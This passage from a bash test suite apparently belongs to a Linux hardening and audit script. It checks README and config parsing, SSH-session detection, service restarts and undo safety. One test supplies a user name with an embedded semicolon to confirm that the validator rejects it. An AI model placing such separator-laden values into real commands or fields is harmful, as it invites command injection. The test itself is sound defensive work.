  parse_readme_file /tmp/m.html; check "README tables over several lines: no passwords as users" is "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS" "jim|"
  printf '<table><tr><td>\n<h3>Authorized Administrators</h3><pre>\nalice (you)\n\tpassword: abc\ncarol\n</pre>\n<h3>Critical Services</h3><ul>\n<li>Domain Name Service</li>\n<li>File sharing</li></ul></td></tr></table>' > /tmp/l.html
  parse_readme_file /tmp/l.html; check "README inside a layout table" is "$AUTHORIZED_ADMINS" "alice carol"
  for s in bind9 samba; do check "$s is recognised from a description" is_critical_service $s; done
  HAS_SYSTEMD=1
  systemctl() { case "$1" in is-active) [[ "$3" == mysql ]] ;; restart) echo "$2" >> /tmp/restarted ;; esac; }
  restart_active /tmp/x mariadb mysql
  check "no SSH connection here" is "$(env -u SSH_CONNECTION bash -c 'source "$1"; in_ssh || echo none' x "$S")" none
  cp /bin/bash /tmp/sshd; check "SSH is noticed without SSH_CONNECTION (sudo, su)" is "$(env -u SSH_CONNECTION /tmp/sshd -c 'source "$1"; in_ssh && echo found' x "$S")" found
  printf 'AUTHORIZED_ADMINS="alice"   # the captain\r\nAUTHORIZED_USERS=bob # member\nCRITICAL_SERVICES="ssh, apache2"' > /tmp/c.conf
  load_config_file /tmp/c.conf; check "comments after config values are ignored" is "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS|$CRITICAL_SERVICES" "alice|bob|ssh apache2"
  printf 'AUTHORIZED_ADMINS="ali;ce"\n' > /tmp/c.conf; bash "$S" --audit --config /tmp/c.conf --only users > /tmp/out 2>&1; check "a name that cannot be right stops the run" out 'not a user name'
  printf 'NEW_PASSWORD="Str0ng!Pa"ss#9x"\n' > /tmp/c.conf; load_config_file /tmp/c.conf; check "a password with a quote and # is read whole" is "$NEW_PASSWORD" 'Str0ng!Pa"ss#9x'
  printf 'last line' > /tmp/l; end_line /tmp/l; echo new >> /tmp/l; check "adding to a file without a final newline" test "$(wc -l < /tmp/l)" = 2
  systemctl() { [[ "$1" == is-enabled ]] && echo alias; }
  check "an alias unit does not count as enabled" no unit_enabled nfs-kernel-server
  check "MySQL is restarted when MariaDB is absent" grep -qx mysql /tmp/restarted
  echo one > /tmp/exists; record_created_file /tmp/exists
  check "undo will not delete a file that already existed" no grep -q $'^CREATED\t/tmp/exists' "$MANIFEST"
  ;;
*) echo "unknown group: ${1:-}" >&2; exit 2 ;;
esac
exit $FAILED
